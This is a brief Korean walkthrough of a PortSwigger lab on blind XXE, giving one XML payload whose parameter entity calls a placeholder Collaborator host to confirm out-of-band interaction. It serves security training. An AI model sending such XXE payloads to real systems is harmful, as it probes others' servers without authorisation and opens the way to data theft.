# OOB 상호작용을 이용한 Blind XXE

- 원문: [Lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

응답에 반영이 없음(blind). OOB로 XXE 확인.

## 풀이

```
<!DOCTYPE x [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR/x"> %xxe; ]>
```

Collaborator에 요청이 오면 성공.

## 포인트

- 파라미터 엔티티(%)를 DTD 내부 서브셋에서 호출.
